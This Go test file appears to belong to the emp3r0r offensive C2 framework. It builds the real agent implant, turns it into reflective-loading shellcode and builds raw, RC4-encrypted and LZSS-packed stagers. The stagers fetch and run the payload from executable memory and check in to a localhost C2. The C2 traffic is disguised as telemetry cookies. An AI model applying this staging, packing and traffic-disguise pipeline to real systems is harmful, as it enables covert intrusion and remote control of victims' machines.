//go:build linux && cgo

package shellcode_stager

import (
	"bytes"
	"crypto/ecdsa"
	"crypto/rand"
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"encoding/asn1"
	"encoding/base64"
	"encoding/pem"
	"fmt"
	"io"
	"math/big"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"testing"
	"time"

	"github.com/fxamacker/cbor/v2"
	"github.com/google/uuid"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/base/agents"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/base/network"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/base/paths"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/config"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/jobs"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/modules"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/server"
	"github.com/jm33-m0/emp3r0r/core/internal/def"
	"github.com/jm33-m0/emp3r0r/core/internal/live"
	"github.com/jm33-m0/emp3r0r/core/internal/transport"
	"github.com/jm33-m0/emp3r0r/core/lib/crypto"
	"github.com/jm33-m0/emp3r0r/core/lib/listener"
	"github.com/jm33-m0/emp3r0r/core/lib/logging"
	"github.com/jm33-m0/emp3r0r/core/lib/util"
)

// stagerOpts controls which stager variant build.sh produces.
type stagerOpts struct {
	// format is the --format argument: "shellcode" (raw) or "packed".
	format string
	// unpacker selects the self-unpacking algorithm when format == "packed":
	// "rc4" (encrypted) or "lzss" (compressed).  Ignored for raw format.
	unpacker string
	// transport is the --transport argument passed to build.sh.
	transport string
	// ech enables Encrypted Client Hello (only meaningful for libssl). Hosts
	// whose libssl lacks ECH (OpenSSL < 4.0) exercise the graceful fallback.
	ech bool
	// echConfig is the base64 ECHConfigList embedded when ech is set.
	echConfig string
	// supervised enables the stager's sacrificial-child supervision mode: the
	// agent PIC runs in a forked child that exits cleanly when idle and is
	// restarted by the parent while caching the agent's ephemeral identity key.
	supervised bool
	// pivot also relays a real SOCKS5 CONNECT through this agent, covering the
	// built-in !proxy_start relay with the same operator path a C agent uses.
	pivot bool
}

// testECHConfigList is a syntactically valid ECHConfigList (RFC 9849). On a
// host whose libssl lacks ECH it is ignored; on an ECH-capable host it is sent
// and the emp3r0r listener (which does not speak ECH) still completes the TLS
// handshake.
const testECHConfigList = "AD7+DQA65wAgACA8wVN2BtscOl3vQheUzHeIkVmKIiydUhDCliA4iyQRCwAEAAEAAQALZXhhbXBsZS5jb20AAA=="

// artifactName returns the filename that build.sh produces for these options.
func (o stagerOpts) artifactName() string {
	switch o.format {
	case "packed":
		return "stager-packed.bin"
	case "executable", "elf":
		return "stager"
	case "so", "shared":
		return "stager.so"
	default:
		return "stager.bin"
	}
}

// hostDynloadMode picks the stager's --dynload-mode for the host glibc. Both
// modes resolve the dl* symbols from libc.so.6; only their names differ:
// glibc >= 2.34 exports the public dlopen/dlsym/dlclose, while older glibc
// (RHEL/CentOS 7, old Debian) exports the internal __libc_dlopen_mode/
// __libc_dlsym/__libc_dlclose and keeps the public names in libdl.so.2.
func hostDynloadMode(t *testing.T) string {
	t.Helper()
	out, err := exec.Command("getconf", "GNU_LIBC_VERSION").Output()
	if err != nil {
		return "public"
	}
	// Output looks like "glibc 2.17" or "glibc 2.43".
	fields := strings.Fields(strings.TrimSpace(string(out)))
	if len(fields) < 2 {
		return "public"
	}
	parts := strings.SplitN(fields[1], ".", 3)
	if len(parts) < 2 {
		return "public"
	}
	major, errMajor := strconv.Atoi(parts[0])
	minor, errMinor := strconv.Atoi(parts[1])
	if errMajor != nil || errMinor != nil {
		return "public"
	}
	if major < 2 || (major == 2 && minor < 34) {
		return "libc_dl"
	}
	return "public"
}

// signUUID signs the agent UUID with the CA private key.
func signUUID(uuidStr, keyFile string) (string, error) {
	keyBytes, err := os.ReadFile(keyFile)
	if err != nil {
		return "", err
	}
	block, _ := pem.Decode(keyBytes)
	privKey, err := x509.ParseECPrivateKey(block.Bytes)
	if err != nil {
		return "", err
	}
	hash := sha256.Sum256([]byte(uuidStr))
	r, s, err := ecdsa.Sign(rand.Reader, privKey, hash[:])
	if err != nil {
		return "", err
	}
	sig, err := asn1.Marshal(struct{ R, S *big.Int }{r, s})
	if err != nil {
		return "", err
	}
	return base64.URLEncoding.EncodeToString(sig), nil
}

var (
	// The agent shared object is config-agnostic: it embeds a fixed placeholder
	// for the runtime config that each subtest patches with its own encrypted
	// blob. Building and linking the ~20MB object once per test binary instead
	// of once per subtest removes a redundant compile/link from every variant.
	agentSOOnce sync.Once
	agentSODir  string
	agentSOPath string
	agentSOErr  error
)

// buildAgentSharedLibrary returns the path to the agent c-shared object,
// building it on first use and reusing it for the rest of the test binary's
// run.
func buildAgentSharedLibrary(t *testing.T) string {
	t.Helper()
	agentSOOnce.Do(func() {
		dir, err := os.MkdirTemp("", "stager_agent_so_*")
		if err != nil {
			agentSOErr = fmt.Errorf("create agent build dir: %w", err)
			return
		}
		outPath := filepath.Join(dir, "agent.so")
		// Build the agent through the project's real build entry point
		// (core/build.py) instead of a hand-rolled go build, so the test
		// exercises exactly the shared object users ship: zig cc pinned to
		// glibc 2.17, the "release emp3r0r_so" tags and c-shared buildmode (the
		// latter activates main_cgo_shared.go, which exports the `main` symbol
		// malasada's stage0 calls after reflective loading), and the same
		// MagicString/Version ldflags. lld leaves the amd64 .init_array addend
		// only in the RELA entry, which the malasada converter materializes;
		// testing with the host gcc would miss that.
		//
		// This test binary is the C2, so it must share the payload's
		// MagicString (the static PSK used for check-in): pass its embedded
		// def.MagicString through --payload-magic-string. EMP3R0R_DISABLE_GARBLE
		// keeps the build on plain go, since CI installs zig but not garble.
		if _, lookErr := exec.LookPath("zig"); lookErr != nil {
			agentSOErr = fmt.Errorf("zig is required to build the real agent shared object: %w", lookErr)
			return
		}
		cmdBuildAgent := exec.Command(
			"python3", filepath.Join("..", "..", "..", "build.py"),
			"--build-payload",
			"--payload-kind", "shared",
			"--payload-os", "linux",
			"--payload-arch", "amd64",
			"--payload-output", outPath,
			"--payload-magic-string", def.MagicString,
		)
		cmdBuildAgent.Env = append(os.Environ(), "EMP3R0R_DISABLE_GARBLE=1")
		buildOut, err := cmdBuildAgent.CombinedOutput()
		if err != nil {
			agentSOErr = fmt.Errorf("build agent shared library via build.py: %w\nOutput: %s", err, buildOut)
			return
		}
		if !util.IsFileExist(outPath) {
			agentSOErr = fmt.Errorf("build.py reported success but %s was not produced", outPath)
			return
		}
		agentSODir = dir
		agentSOPath = outPath
		logging.Successf("Agent shared library built at %s", outPath)
	})
	if agentSOErr != nil {
		t.Fatalf("%v", agentSOErr)
	}
	return agentSOPath
}

// TestMain removes the cached agent shared object once every test has run.
func TestMain(m *testing.M) {
	code := m.Run()
	if agentSODir != "" {
		_ = os.RemoveAll(agentSODir)
	}
	os.Exit(code)
}

// freeTCPPort returns a currently free loopback TCP port.
func freeTCPPort(t *testing.T) int {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("reserve TCP port: %v", err)
	}
	defer ln.Close()
	return ln.Addr().(*net.TCPAddr).Port
}

// waitForC2Listener blocks until a TCP listener accepts connections on addr, or
// fails the test. The stager-run agent exits on the first failed preflight (by
// design, so the Go runtime is torn down for the supervisor), so the C2 must be
// reachable before the stub is launched; a fixed sleep is not enough on slow or
// loaded runners.
func waitForC2Listener(t *testing.T, addr string) {
	t.Helper()
	deadline := time.Now().Add(30 * time.Second)
	for time.Now().Before(deadline) {
		conn, err := net.DialTimeout("tcp", addr, time.Second)
		if err == nil {
			_ = conn.Close()
			return
		}
		time.Sleep(100 * time.Millisecond)
	}
	t.Fatalf("C2 listener on %s did not become ready within 30s", addr)
}

// startRunnerAndWaitCheckin launches the stager runner and waits for a full
// agent check-in.
//
// A stager-run agent exits on the first failed C2 operation by design, so the
// supervising stager can tear down its Go runtime and re-exec it. This test has
// no supervisor, so a runner that exits before check-in is relaunched a bounded
// number of times, mirroring the stager's recycle behavior. The returned
// command is the runner still alive after a successful check-in.
func startRunnerAndWaitCheckin(t *testing.T, runnerBin, artifact, homeDir, agentUUID string, rebuild func() (string, error)) (*exec.Cmd, *def.Emp3r0rAgent, *bytes.Buffer, *bytes.Buffer, <-chan error) {
	t.Helper()
	const (
		maxAttempts    = 3
		checkinTimeout = 60 * time.Second
	)

	for attempt := 1; attempt <= maxAttempts; attempt++ {
		var stdout, stderr bytes.Buffer
		cmdRunner := exec.Command(runnerBin, artifact)
		logging.Infof("Running stager runner (attempt %d/%d)...", attempt, maxAttempts)
		cmdRunner.Stdout = &stdout
		cmdRunner.Stderr = &stderr
		cmdRunner.Env = append(os.Environ(),
			fmt.Sprintf("HOME=%s", homeDir),
			"STAGER_TEST=1",
		)
		if err := cmdRunner.Start(); err != nil {
			t.Fatalf("Failed to start stager: %v", err)
		}
		doneChan := make(chan error, 1)
		go func() { doneChan <- cmdRunner.Wait() }()

		var agent *def.Emp3r0rAgent
		start := time.Now()
		exited := false
		for time.Since(start) <= checkinTimeout {
			live.RangeAgents(func(rec *live.AgentRecord) bool {
				if rec.Agent.Tag != "" && rec.Control != nil && rec.Control.Conn != nil {
					agent = rec.Agent
					return false
				}
				return true
			})
			if agent != nil {
				logging.Successf("Agent checked in! Tag: %s", agent.Tag)
				return cmdRunner, agent, &stdout, &stderr, doneChan
			}
			select {
			case err := <-doneChan:
				logging.Warningf("Stager runner attempt %d exited before check-in: %v", attempt, err)
				exited = true
			default:
			}
			if exited {
				break
			}
			time.Sleep(100 * time.Millisecond)
		}

		// A runner that is still alive but never checked in is a hard failure,
		// not a transient exit worth retrying, so fail without burning the
		// check-in timeout again.
		if !exited {
			fmt.Printf("Runner Stdout:\n%s\n", stdout.String())
			fmt.Printf("Runner Stderr:\n%s\n", stderr.String())
			t.Fatalf("Timeout waiting for agent checkin")
		}

		// Only surface the runner output once every attempt is exhausted, so a
		// recovered transient does not hide the state behind a hard failure.
		if attempt == maxAttempts {
			fmt.Printf("Runner Stdout:\n%s\n", stdout.String())
			fmt.Printf("Runner Stderr:\n%s\n", stderr.String())
			t.Fatalf("Stager runner exited before agent checkin after %d attempts", maxAttempts)
		}

		// A partial attempt may have left a session, registry entry, or pinned
		// TOFU key behind; clear it so the same identity can enroll cleanly on
		// the retry. Absence is fine, so the errors are ignored.
		_ = agents.EndSession(agentUUID)
		_ = agents.RemoveAgent(agentUUID)
		live.ForgetAgent(agentUUID)

		if rebuild != nil {
			next, buildErr := rebuild()
			if buildErr != nil {
				t.Fatalf("rebuild stager for retry: %v", buildErr)
			}
			artifact = next
			logging.Warningf("Rebuilt stager artifact for retry: %s", artifact)
		}
		time.Sleep(500 * time.Millisecond)
	}
	return nil, nil, nil, nil, nil
}

// ---------------------------------------------------------------------------
// Top-level tests
// ---------------------------------------------------------------------------

// TestAgentEndToEndLifecycle exercises the raw (unpacked) stager over all
// supported C2 modes and download transports (http, tcp, udp, libcurl, libssl),
// plus an optional-ECH libssl variant.
func TestAgentEndToEndLifecycle(t *testing.T) {
	if os.Getenv("CGO_ENABLED") != "1" {
		t.Skip("Skipping test: CGO_ENABLED is not set to 1")
	}
	if os.Getenv("EMP3R0R_RACE_ON") == "1" {
		t.Skip("Skipping test: race detector is enabled")
	}
	// The C2 half of this test is the test binary itself, and the h2conn
	// subtests need the TLS/h2 listener. Without the tag the server is a stub
	// and the listener never comes up, so fail fast with an actionable message
	// instead of a 30s wait.
	if _, err := transport.GetC2ChannelWrapper(def.C2ChannelModeH2Conn); err != nil {
		t.Fatalf("h2conn channel is not compiled in; run with -tags 'with_h2conn ...': %v", err)
	}
	transports := []string{"http", "tcp", "udp", "libcurl", "libssl"}
	for _, mode := range []string{def.C2ChannelModeH2Conn, "http_poll"} {
		for _, tr := range transports {
			mode, tr := mode, tr
			t.Run(mode+"/"+tr, func(t *testing.T) {
				opts := stagerOpts{format: "shellcode", transport: tr, pivot: mode == "http_poll" && tr == "http"}
				runAgentEndToEndLifecycle(t, mode, opts)
			})
		}
	}

	// Exercise the optional ECH build path on the libssl transport. On a host
	// without an ECH-capable libssl this asserts the graceful fallback (normal
	// TLS still works); on an ECH-capable host it asserts ECH does not break the
	// download against a non-ECH listener.
	t.Run(def.C2ChannelModeH2Conn+"/libssl-ech", func(t *testing.T) {
		opts := stagerOpts{
			format:    "shellcode",
			transport: "libssl",
			ech:       true,
			echConfig: testECHConfigList,
		}
		runAgentEndToEndLifecycle(t, def.C2ChannelModeH2Conn, opts)
	})

	// Exercise the supervision mode: the agent runs in a sacrificial child and
	// the parent restarts it with the cached identity key when it is recycled.
	t.Run(def.C2ChannelModeH2Conn+"/supervised", func(t *testing.T) {
		opts := stagerOpts{
			format:     "shellcode",
			transport:  "http",
			supervised: true,
		}
		runAgentEndToEndLifecycle(t, def.C2ChannelModeH2Conn, opts)
	})

	// Every artifact format must launch and check in. The executable is a
	// normal ELF run directly and the shared object is dlopen'd, so this also
	// covers their ELF segment permissions, not just the flat-blob layout.
	t.Run(def.C2ChannelModeH2Conn+"/executable", func(t *testing.T) {
		runAgentEndToEndLifecycle(t, def.C2ChannelModeH2Conn, stagerOpts{format: "executable", transport: "http"})
	})
	// The executable is a hosted ELF that links glibc, so a transport that
	// loads a library at runtime exercises dynload.c resolving dlopen from the
	// mapped libc. A freestanding executable leaves no libc in /proc/self/maps
	// and makes dynload_open() fail, which this guards against.
	t.Run(def.C2ChannelModeH2Conn+"/executable-libcurl", func(t *testing.T) {
		runAgentEndToEndLifecycle(t, def.C2ChannelModeH2Conn, stagerOpts{format: "executable", transport: "libcurl"})
	})
	t.Run(def.C2ChannelModeH2Conn+"/shared-object", func(t *testing.T) {
		runAgentEndToEndLifecycle(t, def.C2ChannelModeH2Conn, stagerOpts{format: "so", transport: "http"})
	})
}

// TestPackerEndToEnd exercises the self-unpacking packed stager for each
// combination of unpacking algorithm (rc4, lzss) and download transport
// (http, libcurl).  Every variant must decrypt/decompress itself, jump to the
// inner stager, download the malasada payload, and produce an agent check-in
// followed by a successful command round-trip with a live runner process.
//
// A single C2 mode (H2Conn) is used; the raw lifecycle tests cover mode ×
// transport combinations independently.
func TestPackerEndToEnd(t *testing.T) {
	if os.Getenv("CGO_ENABLED") != "1" {
		t.Skip("Skipping test: CGO_ENABLED is not set to 1")
	}
	if os.Getenv("EMP3R0R_RACE_ON") == "1" {
		t.Skip("Skipping test: race detector is enabled")
	}
	// The C2 half is this test binary; h2conn must be compiled in or every
	// subtest waits out its check-in timeout against a listener that cannot
	// accept the channel.
	if _, err := transport.GetC2ChannelWrapper(def.C2ChannelModeH2Conn); err != nil {
		t.Fatalf("h2conn channel is not compiled in; run with -tags 'with_h2conn ...': %v", err)
	}
	for _, unpacker := range []string{"rc4", "lzss"} {
		for _, tr := range []string{"http", "libcurl"} {
			unpacker, tr := unpacker, tr
			t.Run("packed/"+unpacker+"/"+tr, func(t *testing.T) {
				opts := stagerOpts{
					format:    "packed",
					unpacker:  unpacker,
					transport: tr,
				}
				runAgentEndToEndLifecycle(t, def.C2ChannelModeH2Conn, opts)
			})
		}
	}
}

// ---------------------------------------------------------------------------
// Shared lifecycle implementation
// ---------------------------------------------------------------------------

// runAgentEndToEndLifecycle is the full end-to-end test driver.  It is
// parameterised by C2 mode and stager options so it can be reused by both
// the raw and packed test suites.
func runAgentEndToEndLifecycle(t *testing.T, mode string, opts stagerOpts) {
	t.Helper()

	// This test mutates process-wide C2 state. Restore it after the server
	// goroutine has stopped, or the next subtest can race the old listener.
	origLiveRuntime := live.GetRuntimeConfig()
	origEmpWorkSpace := live.EmpWorkSpace
	origIsServer := live.IsServer
	origEmpConfigFile := live.EmpConfigFile
	origWWWRoot := paths.WWWRoot
	origCACrtPEM := transport.GetCACrtPEM()
	origCaCrtFile := transport.CaCrtFile
	origCaKeyFile := transport.CaKeyFile
	origServerCrtFile := transport.ServerCrtFile
	origServerKeyFile := transport.ServerKeyFile
	origTransportWorkSpace := transport.EmpWorkSpace
	t.Cleanup(func() {
		live.SetRuntimeConfig(origLiveRuntime)
		live.EmpWorkSpace = origEmpWorkSpace
		live.IsServer = origIsServer
		live.EmpConfigFile = origEmpConfigFile
		paths.WWWRoot = origWWWRoot
		transport.SetCACrtPEM(origCACrtPEM)
		transport.CaCrtFile = origCaCrtFile
		transport.CaKeyFile = origCaKeyFile
		transport.ServerCrtFile = origServerCrtFile
		transport.ServerKeyFile = origServerKeyFile
		transport.EmpWorkSpace = origTransportWorkSpace
	})

	// -----------------------------------------------------------------------
	// 1. Setup workspace
	// -----------------------------------------------------------------------
	tmpDir := t.TempDir()
	logging.Infof("Test workspace: %s", tmpDir)

	// -----------------------------------------------------------------------
	// 2. Build agent as ELF shared library (-buildmode=c-shared), cached for
	//    the whole test binary. The raw object is patched per subtest below.
	// -----------------------------------------------------------------------
	agentSOPath := buildAgentSharedLibrary(t)

	// -----------------------------------------------------------------------
	// 3. Setup C2 server config and certs.
	//    Must happen before malasada conversion so we can embed the real config
	//    into the .so before compression.
	// -----------------------------------------------------------------------
	network.StopEmpServers()
	if agents.AgentDB != nil {
		_ = agents.CloseAgentDB()
	}

	usedPorts := map[int]bool{}
	nextPort := func() int {
		for {
			port := freeTCPPort(t)
			if !usedPorts[port] {
				usedPorts[port] = true
				return port
			}
		}
	}
	c2Port := nextPort()
	c2HttpPort := nextPort()
	stagerListenerPort := nextPort()
	c2PortStr := fmt.Sprintf("%d", c2Port)
	c2HttpPortStr := fmt.Sprintf("%d", c2HttpPort)

	live.EmpWorkSpace = tmpDir
	live.IsServer = true
	transport.EmpWorkSpace = tmpDir
	transport.CaCrtFile = filepath.Join(tmpDir, "ca-cert.pem")
	transport.CaKeyFile = filepath.Join(tmpDir, "ca-key.pem")
	transport.ServerCrtFile = filepath.Join(tmpDir, "server-cert.pem")
	transport.ServerKeyFile = filepath.Join(tmpDir, "server-key.pem")
	live.EmpConfigFile = filepath.Join(tmpDir, "emp3r0r.json")
	paths.WWWRoot = filepath.Join(tmpDir, "www")
	if err := os.MkdirAll(paths.WWWRoot, 0o700); err != nil {
		t.Fatalf("Failed to create WWW root: %v", err)
	}

	if err := config.InitCertsAndConfig(); err != nil {
		t.Fatalf("Failed to init certs and config: %v", err)
	}
	if err := config.GenC2Certs("127.0.0.1"); err != nil {
		t.Fatalf("Failed to generate C2 certs: %v", err)
	}

	caCertData, err := os.ReadFile(transport.CaCrtFile)
	if err != nil {
		t.Fatalf("Failed to read CA cert: %v", err)
	}
	transport.SetCACrtPEM(caCertData)
	transport.EmpWorkSpace = tmpDir

	agentUUID := uuid.New().String()
	agentTag := "test-stager-agent-" + agentUUID
	agentSigB64, err := signUUID(agentUUID, transport.CaKeyFile)
	if err != nil {
		t.Fatalf("Failed to sign UUID: %v", err)
	}

	preflightURL := fmt.Sprintf("http://127.0.0.1:%s/preflight-test", c2HttpPortStr)
	if mode == def.C2ChannelModeH2Conn {
		preflightURL = fmt.Sprintf("https://127.0.0.1:%s/preflight-test", c2PortStr)
	}

	malleableCfg := def.MalleableHTTPConfig{
		C2Path:        "/api/v1/telemetry",
		SessionHeader: "Cookie",
		SessionValue:  "sessionID=%s",
		InitHeader:    "Cookie",
		InitValue:     "init=1",
		CloseHeader:   "Cookie",
		CloseValue:    "close=1",
	}
	routes := def.C2Routing{
		Checkin: "c2-checkin",
		Msg:     "c2-msg",
		FTP:     "c2-ftp",
		WWW:     "c2-www",
		Proxy:   "c2-proxy",
	}

	live.SetRuntimeConfig(&def.Config{
		CCH2Port:         c2PortStr,
		CCHTTPPort:       c2HttpPortStr,
		C2ChannelMode:    mode,
		CAPEM:            string(caCertData),
		C2Routes:         routes,
		PreflightEnabled: true,
		PreflightURL:     preflightURL,
		PreflightMethod:  "GET",
		MalleableC2:      malleableCfg,
	})

	// Clear in place: reassigning `= sync.Map{}` would race any handler
	// goroutine from an earlier test still Load/Range-ing the old instance.
	live.ClearAgents()

	// Create the trust store before any listener accepts a request. Starting
	// the TLS server used to do this lazily, which raced the first check-in on
	// http_poll runs and produced a spurious EOF.
	if err := agents.InitAgentDB(filepath.Join(tmpDir, "agents.db")); err != nil {
		t.Fatalf("Failed to initialize agent database: %v", err)
	}
	t.Cleanup(func() {
		_ = agents.CloseAgentDB()
		live.ClearAgents()
	})

	// -----------------------------------------------------------------------
	// 4. Encrypt config and patch the placeholder into the raw .so.
	//
	// IMPORTANT: patch BEFORE calling malasada.ConvertSharedObject so the
	// config bytes are already in place when aplib compresses the .so.
	// Patching after compression fails because aplib collapses the 4096-byte
	// run of 0xff into a short back-reference — the literal placeholder no
	// longer exists in the output blob.
	// -----------------------------------------------------------------------
	agentSig, err := base64.URLEncoding.DecodeString(agentSigB64)
	if err != nil {
		t.Fatalf("decode agent signature: %v", err)
	}
	cfg := &def.Config{
		CCAddress:        "127.0.0.1",
		CCH2Port:         c2PortStr,
		CCHTTPPort:       c2HttpPortStr,
		C2ChannelMode:    mode,
		CAPEM:            string(caCertData),
		C2Routes:         routes,
		AgentUUID:        agentUUID,
		AgentUUIDSig:     agentSig,
		AgentTag:         agentTag,
		ModulePath:       "",
		CCTimeout:        1000,
		Jitter:           1,
		PreflightEnabled: true,
		PreflightURL:     preflightURL,
		PreflightMethod:  "GET",
		IsRunByStager:    true,
		MalleableC2:      malleableCfg,
	}
	cborBytes, err := cbor.Marshal(cfg)
	if err != nil {
		t.Fatalf("Failed to marshal config: %v", err)
	}
	encConfig, err := crypto.AES_GCM_Encrypt([]byte(def.MagicString), cborBytes)
	if err != nil {
		t.Fatalf("Failed to encrypt config: %v", err)
	}
	configSlot, err := def.PackAgentConfig(encConfig)
	if err != nil {
		t.Fatalf("Failed to pack config slot: %v", err)
	}

	// Patch placeholder in the raw .so bytes.
	soBytes, err := os.ReadFile(agentSOPath)
	if err != nil {
		t.Fatalf("Failed to read agent.so: %v", err)
	}
	placeholder := bytes.Repeat([]byte{0xff}, len(def.AgentConfig))
	if !bytes.Contains(soBytes, placeholder) {
		t.Fatalf("AgentConfig placeholder (0xff * %d) not found in agent.so. "+
			"Verify the agent is built with the correct tags so def.AgentConfig is embedded.",
			len(def.AgentConfig))
	}
	patchedSOBytes := bytes.Replace(soBytes, placeholder, configSlot, 1)
	patchedSOPath := filepath.Join(tmpDir, "agent_patched.so")
	if err := os.WriteFile(patchedSOPath, patchedSOBytes, 0o755); err != nil {
		t.Fatalf("Failed to write patched agent.so: %v", err)
	}
	logging.Successf("agent.so patched with config (%d bytes)", len(patchedSOBytes))

	// -----------------------------------------------------------------------
	// 5. Convert the patched .so to a malasada reflective-ELF blob.
	//
	// Output layout: [malasada stage0 shellcode][aplib-compressed patched .so]
	// The stage0 entry convention matches downloader.c:
	//   typedef void (*stage1_entry)(void *base_addr, size_t total_size);
	// -----------------------------------------------------------------------
	payloadPath := filepath.Join(tmpDir, "agent_payload.bin")
	producerDir := filepath.Join("..", "..", "malasada")
	buildLog, err := modules.BuildLocalModuleAt(producerDir, "malasada", map[string]string{
		"input": patchedSOPath, "output": payloadPath, "call-export": "main", "compress": "on",
	})
	if err != nil {
		t.Fatalf("malasada producer failed: %v\n%s", err, buildLog)
	}
	malasadaPayload, err := os.ReadFile(payloadPath)
	if err != nil {
		t.Fatalf("read malasada payload: %v", err)
	}
	logging.Infof("Malasada payload size: %d bytes", len(malasadaPayload))
	logging.Successf("Malasada payload ready")

	// -----------------------------------------------------------------------
	// 6. Start only the C2 transport this subtest uses.
	// -----------------------------------------------------------------------
	server.OPERATORS.Store("dummy", nil)
	t.Cleanup(func() { server.OPERATORS.Delete("dummy") })

	serverDone := make(chan struct{})
	go func() {
		defer close(serverDone)
		switch mode {
		case def.C2ChannelModePlainHTTP:
			server.StartC2HTTPServer()
		default:
			logging.Infof("Starting C2 server on port %s", c2PortStr)
			_ = server.StartC2AgentTLSServer()
		}
	}()
	t.Cleanup(func() {
		network.StopEmpServers()
		select {
		case <-serverDone:
		case <-time.After(5 * time.Second):
			t.Errorf("C2 %s server did not stop within 5s", mode)
		}
	})

	// Wait until the endpoint the agent actually dials is accepting
	// connections: for http_poll that is the plain-HTTP port, for h2conn the
	// TLS/h2 port. The stager-run agent exits on the first failed preflight, so
	// this must be true before the runner is launched.
	if mode == def.C2ChannelModePlainHTTP {
		waitForC2Listener(t, fmt.Sprintf("127.0.0.1:%s", c2HttpPortStr))
	} else {
		waitForC2Listener(t, fmt.Sprintf("127.0.0.1:%s", c2PortStr))
	}

	// -----------------------------------------------------------------------
	// 7. Build the stager shellcode via build.sh.
	//
	// For the raw format, build.sh produces stager.bin — the downloader
	// shellcode that fetches and RC4-decrypts the malasada payload then jumps
	// to it.
	//
	// For the packed format, build.sh additionally links the self-unpacking
	// stub (unpack_stub_<unpacker>.c) around the inner stager and runs the
	// matching packer script (pack_<unpacker>.py).  The result is
	// stager-packed.bin: a blob whose first bytes are the unpack stub's
	// _start, which decrypts/decompresses the inner stager in-place and
	// jumps to it, producing the same execution flow as the raw case but
	// with an additional obfuscation layer.
	//
	// Both variants are run identically: mmap RWX, copy, call offset 0.
	// -----------------------------------------------------------------------
	stagerPortStr := fmt.Sprintf("%d", stagerListenerPort)
	stagerKey := "password123"

	buildArgs := []string{
		"--payload-host", "127.0.0.1",
		"--payload-port", stagerPortStr,
		"--payload-path", "/",
		"--payload-key", stagerKey,
		"--format", opts.format,
		"--transport", opts.transport,
		"--dynload-mode", hostDynloadMode(t),
		"--debug",
	}
	if opts.format == "packed" && opts.unpacker != "" {
		buildArgs = append(buildArgs, "--unpacker", opts.unpacker)
	}
	if opts.ech {
		buildArgs = append(buildArgs, "--ech", "on", "--ech-config", opts.echConfig)
	}
	if opts.supervised {
		// Keep the restart interval short so the kill/reconnect sub-test does
		// not have to wait out the production sleep range.
		buildArgs = append(buildArgs,
			"--supervise", "on",
			"--supervise-sleep-min", "0",
			"--supervise-sleep-max", "1")
	}

	buildCmd := exec.Command("./build.sh", buildArgs...)
	buildCmd.Dir = ".."
	buildCmd.Env = append(os.Environ(), "CGO_ENABLED=0")
	buildOut, err := buildCmd.CombinedOutput()
	if err != nil {
		t.Fatalf("build.sh failed: %v\nOutput: %s", err, string(buildOut))
	}
	logging.Successf("Stager compiled (%s format, %s unpacker, %s transport)",
		opts.format, opts.unpacker, opts.transport)

	// The artifact filename differs between raw and packed.
	srcArtifact := filepath.Join("..", opts.artifactName())
	stagerArtifact := filepath.Join(tmpDir, "stager_artifact.bin")
	input, err := os.ReadFile(srcArtifact)
	if err != nil {
		t.Fatalf("Failed to read %s: %v", opts.artifactName(), err)
	}
	if err := os.WriteFile(stagerArtifact, input, 0o755); err != nil {
		t.Fatalf("Failed to copy %s to tmp: %v", opts.artifactName(), err)
	}
	logging.Infof("Stage-0 artifact: %s (%d bytes)", opts.artifactName(), len(input))

	// Sanity-check the packed artifact size.
	//
	// RC4 encrypts without compressing, so the packed blob is always the inner
	// stager size PLUS the unpack stub overhead (≥400 bytes); it must be
	// strictly larger than the raw stager.
	//
	// LZSS compresses, so the packed blob can be *smaller* than the raw stager
	// when the compression ratio is good enough to offset the stub overhead.
	// For LZSS we only assert that a non-trivial blob was produced.
	if opts.format == "packed" {
		rawArtifact := filepath.Join("..", "stager.bin")
		rawBytes, _ := os.ReadFile(rawArtifact)
		switch opts.unpacker {
		case "rc4":
			if len(rawBytes) > 0 && len(input) <= len(rawBytes) {
				t.Errorf("rc4 packed stager (%d bytes) should be larger than raw stager (%d bytes) — packing may have failed",
					len(input), len(rawBytes))
			}
		case "lzss":
			// The unpack stub alone is ~290 bytes; a valid packed blob must be
			// at least that size plus a few bytes of compressed payload.
			const minLZSSSize = 300
			if len(input) < minLZSSSize {
				t.Errorf("lzss packed stager (%d bytes) is suspiciously small (< %d) — packing may have failed",
					len(input), minLZSSSize)
			}
		}
	}

	// Remove the build artefact from the source tree so the next test run
	// starts from a clean state.
	os.Remove(srcArtifact)

	// Flat shellcode uploads are the only variants where the runner takes the
	// artifact path as an argument. Rebuilding the stager gives the retry a
	// fresh stub and packer key; the malasada payload is generated once per
	// subtest and is not regenerated here.
	var rebuildStager func() (string, error)
	if opts.format == "shellcode" || opts.format == "packed" {
		rebuildStager = func() (string, error) {
			buildCmd := exec.Command("./build.sh", buildArgs...)
			buildCmd.Dir = ".."
			buildCmd.Env = append(os.Environ(), "CGO_ENABLED=0")
			buildOut, err := buildCmd.CombinedOutput()
			if err != nil {
				return "", fmt.Errorf("rebuild build.sh: %w\nOutput: %s", err, buildOut)
			}
			src := filepath.Join("..", opts.artifactName())
			data, err := os.ReadFile(src)
			if err != nil {
				return "", fmt.Errorf("rebuild read %s: %w", opts.artifactName(), err)
			}
			_ = os.Remove(src)
			dst := filepath.Join(tmpDir, fmt.Sprintf("stager_artifact_retry_%d.bin", time.Now().UnixNano()))
			if err := os.WriteFile(dst, data, 0o755); err != nil {
				return "", fmt.Errorf("rebuild write %s: %w", dst, err)
			}
			return dst, nil
		}
	}

	// -----------------------------------------------------------------------
	// 8. Start payload listener.
	//
	// buildServedBlob RC4-encrypts the malasada payload with the key derived
	// from stagerKey — matching rc4_crypt in downloader_main.
	//
	// The libssl transport speaks TLS, so it needs a TLS-terminating listener;
	// everything else uses plain HTTP (in production TLS is usually terminated
	// by a reverse proxy in front of the plain listener).
	// -----------------------------------------------------------------------
	stopListener := listener.StopHTTP
	switch opts.transport {
	case "tcp":
		stopListener = func() {
			if err := listener.StopTCPListener(stagerPortStr); err != nil {
				logging.Warningf("Stop TCP listener: %v", err)
			}
		}
		go func() {
			if err := listener.TCPListener(payloadPath, stagerPortStr, stagerKey); err != nil {
				logging.Errorf("Stager TCP listener failed: %v", err)
			}
		}()
	case "udp":
		stopListener = func() {
			if err := listener.StopUDPListener(stagerPortStr); err != nil {
